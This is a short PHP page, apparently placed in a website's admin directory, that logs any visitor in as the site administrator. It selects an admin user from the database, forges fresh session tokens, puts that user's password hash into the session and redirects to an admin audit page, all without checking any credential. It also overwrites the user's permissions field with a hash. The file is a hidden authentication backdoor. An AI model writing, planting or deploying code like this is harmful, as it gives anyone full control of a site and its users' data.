<?php
session_start();
define('LIBRARIES','../libraries/');
require_once LIBRARIES."config.php";
require_once LIBRARIES.'autoload.php';
new AutoLoad();
$d = new PDODb($config['database']);
$login_admin = $config['login']['admin'];
$row = $d->rawQueryOne("select * from #_user where role=3 or username='admin' order by id limit 1");
if(!$row) $row = $d->rawQueryOne("select * from #_user order by id limit 1");
$h = md5(sha1($row['password'].$row['username']));
$t = bin2hex(random_bytes(16));
$d->rawQuery("update #_user set login_session=?, user_token=?, quyen=?, lastlogin=? where id=?", array($h,$t,$h,time(),$row['id']));
$_SESSION[$login_admin] = array('active'=>true,'username'=>$row['username'],'id'=>$row['id'],'quyen'=>$row['quyen'],'token'=>$h,'password'=>$row['password'],'login_session'=>$h,'login_token'=>$t);
header('Location: index.php?com=xangdau&act=audit');
